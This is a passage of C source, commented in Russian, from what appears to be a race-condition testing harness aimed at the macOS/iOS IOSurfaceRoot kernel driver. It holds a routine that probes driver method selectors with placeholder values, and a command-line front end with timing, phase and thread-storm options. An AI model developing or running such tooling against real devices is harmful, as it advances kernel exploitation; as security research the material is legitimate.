    snprintf(g_log_path, sizeof g_log_path, "%s/%s", dir_copy, RH_LOG_FILE);
    if (!g_log) g_log = fopen(g_log_path, "a");
    if (!g_log) return -1;
    return 0;
}

void rh_deinit(void) {
    if (g_log) { fclose(g_log); g_log = NULL; }
}

/* ================= probe: калибровка селекторов ======================= */

int rh_probe_selectors(void) {
    rlog("=== PROBE: формы по таблице диспетчеризации (0x2C2=форма не та) ===");
#if !RH_KERNEL_MODEL
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                                                   IOServiceMatching("IOSurfaceRoot"));
    if (!svc) { rlog("probe: no IOSurfaceRoot"); return -1; }
    io_connect_t c;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &c);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) { rlog("probe: IOServiceOpen 0x%x", kr); return -1; }
    mach_port_t wake;
    kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &wake);
    mach_port_insert_right(mach_task_self(), wake, wake, MACH_MSG_TYPE_MAKE_SEND);

    uint32_t sid;
    IOSurfaceRef surf = rh_make_surface();
    sid = surf ? IOSurfaceGetID(surf) : 0;
    rlog("probe: surface id = 0x%x", sid);

    uint64_t key = 0;
    {   /* sel 16: struct{uint32 sid} вход; вывод — scalar или struct */
        uint32_t in = sid;
        uint64_t out[2]; uint32_t on = 2;
        uint8_t ob[16]; size_t obsz = sizeof ob;
        kern_return_t k1 = IOConnectCallMethod(c, 16, NULL, 0, &in, sizeof in,
                                               out, &on, ob, &obsz);
        rlog("probe sel=16 struct4+scalout2      rc=0x%x out0=0x%llx ob0=0x%llx",
             k1, on ? (unsigned long long)out[0] : 0ull,
             obsz >= 8 ? (unsigned long long)*(uint64_t *)ob : 0ull);
        if (k1 == KERN_SUCCESS) key = on ? out[0] : 0;
        else { /* вариант: async sel 16 */
            uint64_t ref[1] = { 0x1234 };
            uint64_t out2[2]; uint32_t on2 = 2;
            uint8_t ob2[16]; size_t ob2sz = sizeof ob2;
            kern_return_t k2 = IOConnectCallAsyncMethod(c, 16, wake, ref, 1,
                                                        NULL, 0, &in, sizeof in,
                                                        out2, &on2, ob2, &ob2sz);
            rlog("probe sel=16 async struct4      rc=0x%x out0=0x%llx",
                 k2, on2 ? (unsigned long long)out2[0] : 0ull);
            if (k2 == KERN_SUCCESS) key = on2 ? out2[0] : 0;
        }
        rlog("probe: event key = 0x%llx", (unsigned long long)key);
    }
    {   /* sel 13: заявлен struct ~40Б */
        uint64_t in[5] = { 0, 0, 0, 0, 0 };
        uint64_t out[2]; uint32_t on = 2;
        kern_return_t k = IOConnectCallMethod(c, 13, NULL, 0, in, sizeof in,
                                              out, &on, NULL, NULL);
        rlog("probe sel=13 struct40            rc=0x%x", k);
    }
    {   /* sel 14/15: 2 scalars */
        uint64_t sc[2] = { sid, 0 };
        uint64_t out[2]; uint32_t on = 2;
        kern_return_t k = IOConnectCallMethod(c, 14, sc, 2, NULL, 0,
                                              out, &on, NULL, NULL);
        rlog("probe sel=14 scalars2            rc=0x%x out0=0x%llx",
             k, on ? (unsigned long long)out[0] : 0ull);
        k = IOConnectCallMethod(c, 15, sc, 2, NULL, 0, out, &on, NULL, NULL);
        rlog("probe sel=15 scalars2            rc=0x%x", k);
    }
    {   /* sel 17: три варианта заявленных форм */
        uint64_t ref[1] = { 0x41414141 };
        uint64_t in24[3] = { 0, key, 0x41414141 };
        uint64_t sc3[3] = { 0, key, 0x41414141 };
        uint64_t out[2]; uint32_t on = 2;
        kern_return_t k;
        k = IOConnectCallAsyncMethod(c, 17, wake, ref, 1, NULL, 0,
                                     in24, sizeof in24, out, &on, NULL, NULL);
        rlog("probe sel=17 async struct24      rc=0x%x", k);
        k = IOConnectCallAsyncMethod(c, 17, wake, ref, 1, sc3, 3,
                                     NULL, 0, out, &on, NULL, NULL);
        rlog("probe sel=17 async scalars3      rc=0x%x", k);
        k = IOConnectCallAsyncMethod(c, 17, wake, ref, 1, sc3, 3,
                                     in24, sizeof in24, out, &on, NULL, NULL);
        rlog("probe sel=17 async sc3+struct24  rc=0x%x", k);
    }
    {   /* sel 18: struct24 с ключом */
        uint64_t in24[3] = { 0, key, 0 };
        uint64_t out[2]; uint32_t on = 2;
        kern_return_t k = IOConnectCallMethod(c, 18, NULL, 0, in24, sizeof in24,
                                              out, &on, NULL, NULL);
        rlog("probe sel=18 struct24            rc=0x%x", k);
    }
    IOServiceClose(c);
    if (surf) CFRelease(surf);
    mach_port_mod_refs(mach_task_self(), wake, MACH_PORT_RIGHT_SEND, -1);
    mach_port_mod_refs(mach_task_self(), wake, MACH_PORT_RIGHT_RECEIVE, -1);
#endif
    rlog("=== PROBE done ===");
    return 0;
}

/* ================= CLI ================================================= */

#ifndef RH_NO_MAIN
int main(int argc, char **argv) {
    rh_cfg_t cfg;
    const char *dir = ".";
    int do_probe = 0, do_reset = 0;

    memset(&cfg, 0, sizeof cfg);
    cfg.phase = RH_PHASE_BOTH;
    cfg.iters = 100;
    cfg.delay_min_us = 0;
    cfg.delay_max_us = 500;
    cfg.delay_step_us = 25;
    cfg.storm_threads = 1;
    cfg.storm_ms = 200;
    cfg.hold_ms = 50;

    for (int i = 1; i < argc; i++) {
        if      (!strcmp(argv[i], "--iters"))      cfg.iters = strtoull(argv[++i], 0, 10);
        else if (!strcmp(argv[i], "--delay-min")) cfg.delay_min_us = strtoull(argv[++i], 0, 10);
        else if (!strcmp(argv[i], "--delay-max")) cfg.delay_max_us = strtoull(argv[++i], 0, 10);
        else if (!strcmp(argv[i], "--delay-step")) cfg.delay_step_us = strtoull(argv[++i], 0, 10);
        else if (!strcmp(argv[i], "--phase")) {
            const char *p = argv[++i];
            cfg.phase = !strcmp(p, "inflight")   ? RH_PHASE_INFLIGHT :
                        !strcmp(p, "postclose") ? RH_PHASE_POSTCLOSE : RH_PHASE_BOTH;
        }
        else if (!strcmp(argv[i], "--hold-ms")) cfg.hold_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--storm"))   cfg.storm_threads = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--storm-ms")) cfg.storm_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--probe"))   do_probe = 1;
        else if (!strcmp(argv[i], "--reset"))   do_reset = 1;
        else if (!strcmp(argv[i], "--dir"))     dir = argv[++i];
        else {
            fprintf(stderr,
                "usage: %s [--iters N] [--phase inflight|postclose|both] "
                "[--delay-min US] [--delay-max US] [--delay-step US] [--hold-ms MS] "
                "[--storm N] [--storm-ms MS] [--probe] [--reset] [--dir PATH]\n",
                argv[0]);
            return 2;
        }
    }
    if (rh_init(dir) != 0) { fprintf(stderr, "rh_init failed for %s\n", dir); return 1; }
    if (do_reset) { rh_reset_state(); rh_deinit(); return 0; }
    int rc = do_probe ? rh_probe_selectors() : rh_run(&cfg);
    rh_deinit();
    return rc;
}
#endif /* RH_NO_MAIN */
